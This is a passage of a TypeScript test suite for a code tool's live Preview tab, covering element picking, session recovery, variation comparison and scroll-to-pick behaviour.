  const press = (key: string) => act(() => {
    s.overlay.dispatchEvent(new KeyboardEvent("keydown", { key, bubbles: true }));
  });
  press("Enter");
  expect(s.last("pick")).toMatchObject({ handle: "original" });
  s.reply({ cursor: { ...original, path: [2] } });
  expect(badge()?.textContent).toBe("1");
  s.locate(original.box);
  press("ArrowLeft");
  expect(s.last("pick-hover")).toMatchObject({ handle: "original", move: "left" });
  s.reply({ cursor: { ...original, handle: "inserted" } });
  press("Enter");
  s.reply({ t: "pick-error" });
  expect(host.querySelector(".preview-picks__notice")?.textContent).toContain("Could not pick");
  expect(host.querySelectorAll(".preview-picks__badge")).toHaveLength(1);
});

it("turns an exact pick approximate while the Preview is open when its file changes with no fs.changed", async () => {
  let file = "hero-1";
  vi.spyOn(api, "fsStamp").mockImplementation(async (project: string) => ({ project, is_git: true, stamp: "tree", file }));
  fakeSession(stateOf(server()));
  await render(<PreviewTab project="app" />);
  act(() => button("Pick").click());
  const s = stream();
  act(() => s.overlay.focus());
  s.reply();
  vi.useFakeTimers();
  act(() => s.overlay.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true })));
  s.reply({ line: 9, line_status: "exact",
    untrusted: '--- AGENT_BROWSER_PAGE_CONTENT nonce=abc origin=preview ---\n{"file":"src/Hero.tsx"}\n--- END_AGENT_BROWSER_PAGE_CONTENT nonce=abc ---' });
  const chip = () => [...useCodeViewer.getState().picks.values()].flat()[0]?.chip;
  await flush();
  expect(chip()?.meta).toBe("Hero.tsx:9");
  await act(async () => { await vi.advanceTimersByTimeAsync(STAMP_POLL_MS); });
  expect(chip()?.meta).toBe("Hero.tsx:9");
  file = "hero-2"; // two lines added above the element in an outside editor
  await act(async () => { await vi.advanceTimersByTimeAsync(STAMP_POLL_MS); });
  expect(chip()).toMatchObject({ meta: "Hero.tsx:~9", status: "Approximate", number: 1 });
});

it("lets a touch operator move the latest pick without adding a second pick", async () => {
  mocks.mobile = true;
  fakeSession(stateOf(server()));
  await render(<PreviewTab project="app" />);
  act(() => button("Pick").click());
  expect(host.textContent).toContain("Tap to pick · Tap a pick again to drop · Done to stop");
  const { overlay, reply, cursor } = stream();
  act(() => overlay.click());
  reply();
  expect(host.textContent).toContain("Picked: Button");
  expect(button("Child").disabled).toBe(true);
  act(() => button("Parent").click());
  reply({ cursor: { ...cursor, path: [], child: true, tag: "main" } });
  expect(button("Parent").disabled).toBe(true);
  expect(host.textContent).toContain("Picked: Main");
  expect(host.querySelectorAll(".preview-picks__badge")).toHaveLength(1);
  expect(hasButton("Back to message")).toBe(true);
});

describe("picking on a page that moves", () => {
  async function advance(ms: number) {
    await act(async () => { await vi.advanceTimersByTimeAsync(ms); });
  }
  async function picked() {
    vi.useFakeTimers();
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const s = stream();
    act(() => { s.overlay.dispatchEvent(new MouseEvent("pointermove", { bubbles: true })); });
    s.reply({ t: "pick-hover" });
    expect(host.querySelector(".preview-picks__outline")).not.toBeNull();
    act(() => s.overlay.click());
    s.reply();
    expect(badge()?.style.top).toBe("20%");
    return s;
  }

  it("a wheel over the overlay scrolls the page, hides the badge until it is measured again and refreshes the hover", async () => {
    const s = await picked();
    const wheel = new WheelEvent("wheel", { deltaY: 3, deltaMode: 1, bubbles: true, cancelable: true });
    act(() => { s.overlay.dispatchEvent(wheel); });
    expect(wheel.defaultPrevented).toBe(true);
    expect(s.last("pick-scroll")).toMatchObject({ dx: 0, dy: 48 });
    expect(s.sent().filter((m) => m.t === "pick")).toHaveLength(1);
    expect(badge()).toBeNull();
    expect(host.querySelector(".preview-picks__outline")).toBeNull();

    // A measurement from before the scroll never places the badge.
    const before = s.last("pick-locate")!;
    s.locate([.1, .2, .4, .5], before);
    expect(badge()).toBeNull();
    const hovers = s.sent().filter((m) => m.t === "pick-hover").length;
    await advance(SETTLE_MS);
    expect(s.sent().filter((m) => m.t === "pick-hover")).toHaveLength(hovers + 1);
    const after = s.last("pick-locate")!;
    expect(after.request).toBeGreaterThan(before.request);
    s.locate([.1, -.05, .4, .1], after);
    expect(badge()?.style.top).toBe("0%");
    s.locate(null, after);
    act(() => { s.overlay.dispatchEvent(new WheelEvent("wheel", { deltaY: 400, bubbles: true, cancelable: true })); });
    await advance(SETTLE_MS);
    s.locate(null);   // scrolled off screen: no badge anywhere
    expect(badge()).toBeNull();
  });

  it("a touch drag scrolls the page without picking", async () => {
    const s = await picked();
    const touch = (type: string, y: number) => act(() => {
      s.overlay.dispatchEvent(new PointerEvent(type, { bubbles: true, pointerId: 5, pointerType: "touch", clientX: 10, clientY: y }));
    });
    touch("pointerdown", 200);
    touch("pointermove", 197);   // within the tap slop: still a tap
    expect(s.last("pick-scroll")).toBeUndefined();
    touch("pointermove", 170);
    expect(s.last("pick-scroll")).toMatchObject({ dx: 0, dy: 30 });
    touch("pointerup", 170);
    act(() => s.overlay.click());
    expect(s.sent().filter((m) => m.t === "pick")).toHaveLength(1);
    expect(badge()).toBeNull();
    // The next tap picks again.
    touch("pointerdown", 100);
    touch("pointerup", 100);
    act(() => s.overlay.click());
    expect(s.sent().filter((m) => m.t === "pick")).toHaveLength(2);
  });

  it("badges follow their element through a layout change and hide when it is gone", async () => {
    const s = await picked();
    const n = s.sent().filter((m) => m.t === "pick-locate").length;
    s.locate([.1, .2, .4, .5]);
    // A new frame (an edit re-rendered the page) measures the badges again.
    s.deliver({ t: "frame" });
    await advance(200);
    expect(s.sent().filter((m) => m.t === "pick-locate").length).toBeGreaterThan(n);
    s.locate([.5, .7, .6, .8]);
    expect(badge()?.style.left).toBe("50%");
    expect(badge()?.style.top).toBe("70%");
    s.deliver({ t: "frame" });
    await advance(200);
    s.locate(null);   // React replaced or removed the element
    expect(badge()).toBeNull();

    // The page scrolled or navigated by itself: hidden at once, back when measured.
    s.deliver({ t: "frame" });
    await advance(200);
    s.locate([.5, .7, .6, .8]);
    expect(badge()).not.toBeNull();
    s.deliver({ t: "moved" });
    expect(badge()).toBeNull();
    await advance(SETTLE_MS);
    s.locate([.2, .3, .4, .5]);
    expect(badge()?.style.top).toBe("30%");
  });
});

describe("pointer type, not pane width, picks the touch controls", () => {
  afterEach(() => { act(() => useUI.setState({ surfaceModal: null })); });

  it("a mouse in a narrow pane beside chat gets the Click hint and no Back to message", async () => {
    fakeSession(stateOf(server()));
    width = 360;
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("phone");
    act(() => button("Pick").click());
    const help = host.querySelector(".preview-picks__help");
    expect(help?.textContent).toBe("Click to pick or drop · Drag for an area · Double-click or F2 to edit text · Esc to stop");
    // The longer key help stays in the overlay's accessible label.
    const label = host.querySelector(".preview-picks__overlay")?.getAttribute("aria-label") ?? "";
    expect(label).toMatch(/Tab/);
    expect(label).toMatch(/arrow keys/);
    expect(label).toMatch(/Enter/);
    expect(host.textContent).not.toContain("Tap to pick");
    const { overlay, reply } = stream();
    act(() => overlay.click());
    reply();
    expect(host.textContent).not.toContain("Picked:");
    expect(hasButton("Parent")).toBe(false);
    expect(hasButton("Back to message")).toBe(false);
    // Full size hides the chat: now there is a way back to the message.
    act(() => useUI.setState({ surfaceModal: { viewId: "code", state: {} as never } }));
    expect(hasButton("Back to message")).toBe(true);
  });

  it("a coarse pointer in a wide pane gets the Tap hint with Parent and Child", async () => {
    vi.stubGlobal("matchMedia", (query: string) => ({
      matches: query === "(pointer: coarse)", addEventListener() {}, removeEventListener() {},
    }));
    fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("full");
    act(() => button("Pick").click());
    expect(host.textContent).toContain("Tap to pick · Tap a pick again to drop · Done to stop");
    const { overlay, reply } = stream();
    act(() => overlay.click());
    reply();
    expect(host.textContent).toContain("Picked: Button");
    expect(hasButton("Parent") && hasButton("Child")).toBe(true);
    expect(hasButton("Back to message")).toBe(false);
  });
});

describe("session recovery", () => {
  async function advance(ms: number) {
    await act(async () => { await vi.advanceTimersByTimeAsync(ms); });
    await flush();
  }

  it("finishes an in-flight bind before sending the next project's bind across remounts", async () => {
    const session = fakeSession(stateOf(null, ""));
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    let release!: () => void;
    const slow = new Promise<void>((resolve) => { release = resolve; });
    session.bind.mockImplementationOnce(async (project) => {
      await slow;
      const first = stateOf(null, project);
      session.set(first);
      return first;
    });
    await render(<PreviewTab key="app" project="app" />);
    await render(<PreviewTab key="web" project="web" />);
    const phaseWhileWaiting = tab().dataset.phase;
    await act(async () => release());
    await flush();
    expect(phaseWhileWaiting).toBe("binding");
    expect(session.bind.mock.calls.map(([project]) => project)).toEqual(["app", "web"]);
    expect((await api.previewState()).project).toBe("web");
    expect(tab().dataset.phase).toBe("idle");
  });

  it("aborts a stuck bind, frees a later project and retries a still-current timeout", async () => {
    vi.useFakeTimers();
    const { bind } = fakeSession(stateOf(server()));
    const stuck = () => new Promise<PreviewState>(() => {});
    bind.mockImplementationOnce(stuck).mockImplementation(async project => stateOf(server(), project));
    await render(<PreviewTab key="app" project="app" />);
    await render(<PreviewTab key="web" project="web" />);
    await advance(15_000);
    expect(bind.mock.calls[0][1]?.aborted).toBe(true);
    expect(bind.mock.calls[1][0]).toBe("web");
    expect(tab().dataset.phase).toBe("running");

    bind.mockImplementationOnce(stuck);
    await render(<PreviewTab key="app" project="app" />);
    await advance(16_000);
    expect(bind.mock.calls.slice(2).map(([name]) => name)).toEqual(["app", "app"]);
    expect(tab().dataset.phase).toBe("running");
  });

  it("binds again if a poll finds a different project", async () => {
    const session = fakeSession(stateOf(server()));
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    await render(<PreviewTab project="app" />);
    session.set(stateOf(server({ url: "http://localhost:4200/" }), "other"));
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(session.bind.mock.calls.map(([project]) => project)).toEqual(["app", "app"]);
    expect(tab().dataset.phase).toBe("idle");
    expect(session.nav).toHaveBeenCalledTimes(1);
  });

  it("keeps a cached run hidden and never opens its URL before the return bind finishes", async () => {
    const session = fakeSession(stateOf(server()));
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    await render(<PreviewTab project="app" />);
    await render(<PreviewTab project="web" />);
    resetPreviewOpens();
    let finish!: (state: PreviewState) => void;
    session.bind.mockReturnValueOnce(new Promise((resolve) => { finish = resolve; }));
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.phase).toBe("binding");
    expect(host.textContent).toContain("Opening app");
    expect(host.querySelector("[data-testid=preview-address]")).toBeNull();
    expect(session.nav).toHaveBeenCalledTimes(1);
    await act(async () => finish(stateOf(null)));
    await flush();
    expect(tab().dataset.phase).toBe("idle");
  });

  it("keeps Pick and its page through isolated misses, then reports two consecutive failures", async () => {
    vi.useFakeTimers();
    const live = stateOf(server());
    fakeSession(live);
    const miss = new ApiError(503, "offline");
    vi.mocked(api.previewState).mockRejectedValueOnce(miss).mockResolvedValueOnce(live)
      .mockRejectedValueOnce(miss).mockRejectedValueOnce(miss);
    await render(<PreviewTab project="app" />);
    act(() => button("Pick").click());
    const { overlay, reply } = stream();
    act(() => overlay.click());
    reply();
    const page = host.querySelector("iframe");
    for (const ms of [5_000, 1_000, 5_000]) {
      await advance(ms);
      expect(host.querySelector("iframe")).toBe(page);
      expect(button("Pick").getAttribute("aria-pressed")).toBe("true");
      expect(host.querySelector(".preview-picks__badge")?.textContent).toBe("1");
    }
    await advance(1_000);
    expect(host.textContent).toContain("Preview isn’t available");
    expect(host.querySelector("iframe")).toBeNull();
  });

  it("backs off after a network error and a 500 and resumes the live preview", async () => {
    vi.useFakeTimers();
    const session = fakeSession(stateOf(server()));
    const poll = vi.mocked(api.previewState)
      .mockRejectedValueOnce(new TypeError("offline"))
      .mockRejectedValueOnce(new ApiError(500, "restarting"));
    await render(<PreviewTab project="app" />);
    await advance(5_000);
    expect(tab().dataset.phase).toBe("running");
    expect(host.textContent).not.toContain("needs the Browser plugin");
    await advance(1_000);
    expect(host.textContent).toContain("restarting");
    expect(host.textContent).not.toContain("needs the Browser plugin");
    await advance(1_000);
    expect(poll).toHaveBeenCalledTimes(2);
    session.set(stateOf(server({ started_at: 2000, url: "http://localhost:5174/" })));
    await advance(1_000);
    expect(tab().dataset.phase).toBe("running");
    expect(hasButton("Reload")).toBe(true);
    expect(session.nav).toHaveBeenLastCalledWith("open", "http://localhost:5174/", { unlessOnOrigin: true });
  });

  it("retries a failed bind without reopening the tab", async () => {
    vi.useFakeTimers();
    const { bind } = fakeSession(stateOf(server()));
    bind.mockRejectedValueOnce(new ApiError(503, "starting"));
    await render(<PreviewTab project="app" />);
    expect(host.textContent).toContain("Preview isn’t available");
    await advance(1_000);
    expect(bind).toHaveBeenCalledTimes(2);
    expect(tab().dataset.phase).toBe("running");
  });

  it.each(["bind", "poll"])("shows the Browser plugin hint on a %s 404 until the route returns", async (route) => {
    vi.useFakeTimers();
    const { bind } = fakeSession(stateOf(server()));
    const request = route === "bind" ? bind : vi.mocked(api.previewState);
    request.mockRejectedValueOnce(new ApiError(404, "Not Found"));
    await render(<PreviewTab project="app" />);
    if (route === "poll") await advance(5_000);
    expect(host.textContent).toContain("Preview needs the Browser plugin");
    await advance(1_000);
    expect(tab().dataset.phase).toBe("running");
  });
});

describe("Compare (variations, full width only)", () => {
  const variants = (): VariantRow[] => [
    { id: "original", label: "Original", at: 1, active: false, paths: ["src/Hero.tsx"] },
    { id: "a1", label: "Bigger call to action", at: 2, active: false, paths: ["src/Hero.tsx"], screenshot: "data:image/jpeg;base64,QTE=" },
    { id: "b2", label: "Tighter hierarchy", at: 3, active: true, paths: ["src/Hero.tsx"], screenshot: "data:image/jpeg;base64,QjI=" },
  ];

  function showSet(project: string | null = "app", paths = ["src/Hero.tsx"]) {
    resetTurnUndoStore();
    resetVariationsStore();
    const session = chatStore.createSession().id;
    expect(chatStore.getSnapshot().currentSessionId).toBe(session);
    useTurnUndoStore.setState({ rows: { [session]: [{
      turn: "t2", task: null, preview: true, at: 200, project, paths, not_undoable: [],
      changed_during_turn: [], captured_during_command: [], unrecorded: [], undone_paths: [], redoable: false,
    }] } });
    const entries = variants();
    if (!project) entries[0].screenshot = "data:image/jpeg;base64,QkVGT1JF";
    vi.spyOn(api, "fsVariants").mockResolvedValue({ turn: "t2", active: "b2", max: 4, variants: entries, not_included: [] });
    vi.spyOn(api, "fsUndoPreview").mockResolvedValue({ before: "data:image/jpeg;base64,QkVGT1JF", after: null });
    const flip = vi.spyOn(api, "fsVariantSwitch").mockResolvedValue({ variant: "a1", written: ["src/Hero.tsx"], not_included: [], message: "" });
    return { session, flip };
  }

  afterEach(() => act(() => {
    resetTurnUndoStore();
    resetVariationsStore();
  }));

  it.each([[1100, "Compare"], [360, "Back to message"]] as const)(
    "at %ipx an edit keeps %s focusable and announces why it is locked", async (w, name) => {
      width = w;
      mocks.mobile = w === 360;
      fakeSession(stateOf(server()));
      showSet();
      vi.spyOn(api, "previewTextResolve").mockRejectedValue(new ApiError(409, "Refused"));
      await render(<PreviewTab project="app" />);
      act(() => button("Pick").click());
      const { overlay, reply } = stream();
      act(() => overlay.focus());
      reply();
      await act(async () => { overlay.dispatchEvent(new KeyboardEvent("keydown", { key: "F2", bubbles: true })); });
      const control = button(name);
      control.focus();
      expect(document.activeElement).toBe(control);
      expect(control.getAttribute("aria-disabled")).toBe("true");
      expect(document.getElementById(control.getAttribute("aria-describedby")!)?.textContent).toBe(LOCKED_TEXT);
      act(() => control.click());
      expect(host.querySelector("[data-testid=preview-text-edit-live]")?.textContent?.trim()).toBe(LOCKED_TEXT);
      expect(host.querySelector("[data-testid=preview-compare]")).toBeNull();
      expect(host.querySelector(".preview-picks__overlay")).toBe(overlay);
      expect(mocks.prefill).not.toHaveBeenCalled();
    });

  it("at full width shows every version as a labelled frame; selected and focus differ; a cell flips", async () => {
    width = 1100;
    fakeSession(stateOf(server()));
    const { session, flip } = showSet();
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("full");
    expect(host.querySelector("[data-testid=preview-compare]")).toBeNull();

    const toggle = host.querySelector<HTMLButtonElement>("[data-testid=preview-compare-toggle]")!;
    expect(toggle.getAttribute("aria-pressed")).toBe("false");
    await act(async () => toggle.click());
    await flush();
    expect(toggle.getAttribute("aria-pressed")).toBe("true");

    const grid = host.querySelector("[data-testid=preview-compare]")!;
    const cells = [...grid.querySelectorAll<HTMLButtonElement>("button.pl-thumb")];
    // The count is the list's (Original + saved), each labelled "n · name".
    expect(cells.map((c) => c.getAttribute("aria-label"))).toEqual(["1 · Original", "2 · Bigger call to action", "3 · Tighter hierarchy"]);
    expect(cells.map((c) => c.getAttribute("aria-pressed"))).toEqual(["false", "false", "true"]);
    expect(cells[2].classList.contains("pl-thumb--selected")).toBe(true);
    // Original's frame is the turn's pre-turn shot.
    expect(cells.map(c => c.querySelector("img")?.getAttribute("src"))).toEqual([
      "data:image/jpeg;base64,QkVGT1JF", "data:image/jpeg;base64,QTE=", "data:image/jpeg;base64,QjI=",
    ]);
    // The live page stays mounted behind the grid.
    expect(host.querySelector<HTMLElement>(".preview-tab__stage")!.hidden).toBe(true);

    await act(async () => cells[1].click());
    await flush();
    expect(flip).toHaveBeenCalledWith({ session, turn: "t2", variant: "a1" });
  });

  it("a 409 from a cell shows the same conflict alert as the chat row and changes nothing", async () => {
    width = 1100;
    fakeSession(stateOf(server()));
    const { flip } = showSet();
    flip.mockRejectedValueOnce(new ApiError(409, "Nothing was saved.", "conflict", {
      code: "conflict", reason: "Files changed.",
      conflicts: ["src/Hero.tsx", "src/hero.css", "src/a.ts", "src/b.ts"].map((path) => ({ path, reason: `${path} changed.` })),
    }));
    await render(<PreviewTab project="app" />);
    await act(async () => button("Compare").click());
    await flush();
    const grid = host.querySelector("[data-testid=preview-compare]")!;
    await act(async () => grid.querySelectorAll<HTMLButtonElement>("button.pl-thumb")[1].click());
    await flush();
    const alert = grid.querySelector("[data-testid=variations-conflict]")!;
    // The title names the files (truncated like the row's), each one opens in the Diff.
    expect(alert.textContent).toContain("Can't switch: src/Hero.tsx, src/hero.css, src/a.ts and 1 more changed after this turn.");
    expect(alert.textContent).toContain("Nothing was changed.");
    const paths = [...alert.querySelectorAll<HTMLButtonElement>(".variations-row__conflicts button")];
    expect(paths.map((b) => b.textContent)).toEqual(["src/Hero.tsx", "src/hero.css", "src/a.ts", "src/b.ts"]);
    expect(paths[0].title).toBe("src/Hero.tsx changed.");
    // No success state: the selected cell is still the version on disk.
    expect([...grid.querySelectorAll("button.pl-thumb")].map((c) => c.getAttribute("aria-pressed"))).toEqual(["false", "false", "true"]);
  });

  it.each(["original", "a1", "b2"])("hides Compare if %s lacks a picture, even with a turn after-shot", async (missing) => {
    width = 1100;
    fakeSession(stateOf(server()));
    const { session } = showSet();
    await render(<PreviewTab project="app" />);
    await act(async () => button("Compare").click());
    const entries = variants().map(v => v.id === missing ? { ...v, screenshot: undefined } : v);
    vi.mocked(api.fsVariants).mockResolvedValue({ turn: "t2", active: "b2", max: 4, variants: entries, not_included: [] });
    vi.mocked(api.fsUndoPreview).mockResolvedValue({
      before: missing === "original" ? null : "data:image/jpeg;base64,QkVGT1JF", after: "data:image/jpeg;base64,QUZURVI=",
    });
    await act(async () => {
      await client.invalidateQueries({ queryKey: variationsQueryKey(session, "t2") });
      await client.invalidateQueries({ queryKey: ["fs-undo-preview", session, "t2"] });
    });
    await flush();
    expect(hasButton("Compare")).toBe(false);
    expect(host.querySelector("[data-testid=preview-compare]")).toBeNull();
    expect(host.querySelector<HTMLElement>(".preview-tab__stage")!.hidden).toBe(false);
  });

  it.each([
    { project: "web", paths: ["src/Hero.tsx"] },
    { project: null, paths: ["web/src/Hero.tsx", "api/index.ts"] },
    { project: null, paths: ["Hero.tsx"] },
  ])("closes Compare when the turn no longer includes the Preview project ($paths)", async ({ project, paths }) => {
    width = 1100;
    fakeSession(stateOf(server()));
    const { session } = showSet(null, ["web/index.ts", "app/src/Hero.tsx"]);
    await render(<PreviewTab project="app" />);
    await act(async () => button("Compare").click());
    expect(host.querySelector("[data-testid=preview-compare]")).not.toBeNull();

    // Journal updates can change project membership while the variation list is cached.
    const row = useTurnUndoStore.getState().rows[session]![0];
    act(() => useTurnUndoStore.setState({ rows: { [session]: [{ ...row, project, paths }] } }));
    expect(hasButton("Compare")).toBe(false);
    expect(host.querySelector("[data-testid=preview-compare]")).toBeNull();
    expect(host.querySelector<HTMLElement>(".preview-tab__stage")!.hidden).toBe(false);
  });

  it.each([[700, "compact"], [360, "phone"]])("is hidden at %ipx (%s): flip from the chat row instead", async (w, layout) => {
    width = w;
    fakeSession(stateOf(server()));
    showSet();
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe(layout);
    expect(host.querySelector("[data-testid=preview-compare-toggle]")).toBeNull();
    expect(host.querySelector("[data-testid=preview-compare]")).toBeNull();
  });

  it("has no Compare button while no set is showing", async () => {
    width = 1100;
    fakeSession(stateOf(server()));
    resetTurnUndoStore();
    await render(<PreviewTab project="app" />);
    expect(host.querySelector("[data-testid=preview-compare-toggle]")).toBeNull();
  });
});

describe("a variation flip scrolls to the element its turn was about", () => {
  const row = (turn: string, task: string | null, at: number) => ({
    turn, task, preview: true, at, project: "app", paths: ["src/Hero.tsx"], not_undoable: [],
    changed_during_turn: [], captured_during_command: [], unrecorded: [], undone_paths: [] as string[], redoable: false,
  });
  const list = (turn: string) => ({
    turn, active: "b2", max: 4, not_included: [],
    variants: [
      { id: "original", label: "Original", at: 1, active: false, paths: ["src/Hero.tsx"] },
      { id: "a1", label: "Bigger call to action", at: 2, active: false, paths: ["src/Hero.tsx"] },
      { id: "b2", label: "Tighter hierarchy", at: 3, active: true, paths: ["src/Hero.tsx"] },
    ] as VariantRow[],
  });
  type Stream = ReturnType<typeof stream>;
  type Item = { key: string; reveal?: boolean; page?: string; path?: unknown[] };

  let session = "";
  beforeEach(() => {
    vi.useFakeTimers();
    width = 700;   // every width flips (decision 4); only Compare is full-width
    resetTurnUndoStore();
    resetVariationsStore();
    resetTurnPicks();
    session = chatStore.createSession().id;
    vi.spyOn(api, "fsVariants").mockImplementation(async (_s, turn) => list(turn));
  });
  afterEach(() => act(() => {
    resetTurnUndoStore();
    resetVariationsStore();
    resetTurnPicks();
  }));

  async function open(rows: ReturnType<typeof row>[]) {
    fakeSession(stateOf(server()));
    act(() => useTurnUndoStore.setState({ rows: { [session]: rows } }));
    await render(<PreviewTab project="app" />);
    await flush();
    act(() => button("Pick").click());
    return stream();
  }
  /** Pick the element at DOM path `path` on `page` (a draft pick, as the operator does). */
  function pickAt(s: Stream, path: number[], page = "/") {
    act(() => s.overlay.click());
    s.reply({ cursor: { ...s.cursor, path, page } });
  }
  /** Send the message: what ChatSessionSlot.runTurn does when the turn's task id arrives. */
  function send(task: string) {
    const draft = useCodeViewer.getState().picks.get(session) ?? [];
    act(() => {
      recordTurnPicks(session, task, draft);
      removePicks(session, draft);
    });
  }
  async function flip(turn: string) {
    act(() => {
      window.dispatchEvent(new CustomEvent(VARIATION_FLIPPED, { detail: { session, turn, variant: "a1" } }));
    });
    await act(async () => { await vi.advanceTimersByTimeAsync(SETTLE_MS); });
  }
  const lastLocate = (s: Stream) => s.last("pick-locate")?.picks as Item[] | undefined;
  const revealed = (s: Stream) => lastLocate(s)?.filter((p) => p.reveal) ?? [];
  const locates = (s: Stream) => s.sent().filter((m) => m.t === "pick-locate").length;

  it("scrolls to the pick the message was sent with, on the page it was picked on", async () => {
    const s = await open([row("t2", "task-2", 200)]);
    pickAt(s, [4, 2], "/pricing?plan=pro");
    const sent = useCodeViewer.getState().picks.get(session)![0];
    send("task-2");
    expect(useCodeViewer.getState().picks.get(session) ?? []).toEqual([]);   // the draft is empty
    s.locate([.1, .2, .4, .5]);
    await flip("t2");
    expect(lastLocate(s)).toEqual([{
      key: sent.chip.id, handle: undefined, path: [4, 2], tag: "button", page: "/pricing?plan=pro", reveal: true,
    }]);
    // The new version lands a moment later: still revealed while the window lasts…
    s.locate([.1, .2, .4, .5]);
    s.deliver({ t: "frame" });
    await act(async () => { await vi.advanceTimersByTimeAsync(200); });
    expect(revealed(s)).toHaveLength(1);
    // …then measurements stop (no draft pick left to measure).
    s.locate([.1, .2, .4, .5]);
    const count = s.sent().filter((m) => m.t === "pick-locate").length;
    await act(async () => { await vi.advanceTimersByTimeAsync(REVEAL_MS); });
    s.deliver({ t: "frame" });
    await act(async () => { await vi.advanceTimersByTimeAsync(200); });
    expect(s.sent().filter((m) => m.t === "pick-locate")).toHaveLength(count);
    // Flipping never reloads the page.
    expect(s.sent().some((m) => m.t === "reload")).toBe(false);
  });

  it("ignores a different pick in the draft", async () => {
    const s = await open([row("t2", "task-2", 200)]);
    pickAt(s, [4, 2]);
    const sent = useCodeViewer.getState().picks.get(session)![0];
    send("task-2");
    pickAt(s, [0]);   // an unrelated pick (the page's h1) now sits in the message box
    s.locate([.1, .2, .4, .5]);
    await flip("t2");
    const items = lastLocate(s)!;
    expect(items.map((p) => [p.path, Boolean(p.reveal)])).toEqual([[[0], false], [[4, 2], true]]);
    expect(revealed(s)[0].key).toBe(sent.chip.id);
  });

  it.each([
    { what: "the turn had no pick", task: "task-2", record: false },
    { what: "the turn has no task id (journaled before it was recorded)", task: null, record: true },
    { what: "the pick was sent from another device or before a reload", task: "task-2", record: false },
  ])("does not scroll when $what", async ({ task, record }) => {
    const s = await open([row("t2", task, 200)]);
    pickAt(s, [4, 2]);
    if (record) send("task-2");
    else act(() => removePicks(session, useCodeViewer.getState().picks.get(session) ?? []));
    pickAt(s, [0]);   // a draft pick never stands in for the turn's
    s.locate([.1, .2, .4, .5]);
    await flip("t2");
    expect(lastLocate(s)!.map((p) => p.path)).toEqual([[0]]);
    expect(revealed(s)).toEqual([]);
  });

  it("does not scroll for a pick made in another project's Preview", async () => {
    const s = await open([row("t2", "task-2", 200)]);
    pickAt(s, [4, 2]);
    const draft = useCodeViewer.getState().picks.get(session)!;
    act(() => {
      recordTurnPicks(session, "task-2", draft.map((p) => ({ ...p, project: "web" })));
      removePicks(session, draft);
    });
    const before = locates(s);
    await flip("t2");
    expect(locates(s)).toBe(before);   // nothing to measure, nothing to reveal
  });

  it("does not scroll for another project's or another turn's flip", async () => {
    const s = await open([row("t2", "task-2", 200)]);
    pickAt(s, [4, 2]);
    send("task-2");
    const before = locates(s);
    await flip("t1");
    expect(locates(s)).toBe(before);
    act(() => useTurnUndoStore.setState({ rows: { [session]: [{ ...row("t2", "task-2", 200), project: "web" }] } }));
    await flip("t2");
    expect(locates(s)).toBe(before);
  });

  it("two variation sets in one chat each scroll to their own pick", async () => {
    const s = await open([row("t1", "task-1", 100)]);
    pickAt(s, [1, 1]);
    const first = useCodeViewer.getState().picks.get(session)![0].chip.id;
    send("task-1");
    // A later turn, with its own pick, shows a second set.
    pickAt(s, [7]);
    const second = useCodeViewer.getState().picks.get(session)![0].chip.id;
    send("task-2");
    act(() => useTurnUndoStore.setState({ rows: { [session]: [row("t1", "task-1", 100), row("t2", "task-2", 200)] } }));
    await flush();
    s.locate([.1, .2, .4, .5]);   // the second pick's own measurement is answered
    await flip("t2");
    expect(revealed(s).map((p) => p.key)).toEqual([second]);
    // Undo the later turn: the earlier set shows again and flips to its own element.
    s.locate([.1, .2, .4, .5]);
    await act(async () => { await vi.advanceTimersByTimeAsync(REVEAL_MS); });
    act(() => useTurnUndoStore.setState({ rows: { [session]: [
      row("t1", "task-1", 100), { ...row("t2", "task-2", 200), undone_paths: ["src/Hero.tsx"] },
    ] } }));
    await flush();
    await flip("t1");
    expect(revealed(s).map((p) => p.key)).toEqual([first]);
  });

  it("stops when the operator scrolls right after a flip", async () => {
    const s = await open([row("t2", "task-2", 200)]);
    pickAt(s, [4, 2]);
    send("task-2");
    pickAt(s, [0]);
    s.locate([.1, .2, .4, .5]);
    act(() => {
      window.dispatchEvent(new CustomEvent(VARIATION_FLIPPED, { detail: { session, turn: "t2", variant: "a1" } }));
    });
    act(() => { s.overlay.dispatchEvent(new WheelEvent("wheel", { deltaY: 40, bubbles: true, cancelable: true })); });
    await act(async () => { await vi.advanceTimersByTimeAsync(SETTLE_MS); });
    expect(revealed(s)).toEqual([]);
  });
});

describe("area pick (§4.10)", () => {
  const AREA_SOURCE = '--- AGENT_BROWSER_PAGE_CONTENT nonce=def origin=preview ---\n{"file":"src/Hero.tsx","kind":"area"}\n--- END_AGENT_BROWSER_PAGE_CONTENT nonce=def ---';
  const section = { path: [1], tag: "section", component: "Hero", size: [200, 150], child: true, box: [0, 0, .5, .5], handle: "hero" };
  /** The overlay and the stream are 400×300 console px at (0, 0). */
  function sized(el: Element) {
    vi.spyOn(el, "getBoundingClientRect").mockReturnValue(
      { left: 0, top: 0, right: 400, bottom: 300, width: 400, height: 300, x: 0, y: 0, toJSON() {} } as DOMRect);
  }
  function setup() {
    const s = stream();
    sized(s.overlay);
    sized(host.querySelector("iframe")!);
    const pointer = (type: string, x: number, y: number, over: PointerEventInit = {}) => act(() => {
      s.overlay.dispatchEvent(new PointerEvent(type, {
        bubbles: true, pointerId: 1, pointerType: "mouse", button: 0, clientX: x, clientY: y, ...over,
      }));
    });
    const count = (t: string) => s.sent().filter((m) => m.t === t).length;
    /** Answer the pick-area with the server's area reply (container: Hero's section). */
    const answer = (over = {}) => s.reply({
      t: "pick", kind: "area", line: 12, line_status: "exact", untrusted: AREA_SOURCE, cursor: section,
      detail: "Inside Section: Heading, Paragraph, Button +2", ...over,
    });
    /** Mouse-drag from (40, 30) to (140, 90): fractions .1, .1 → .35, .3. */
    function drag() {
      pointer("pointerdown", 40, 30);
      pointer("pointermove", 140, 90);
      pointer("pointerup", 140, 90);
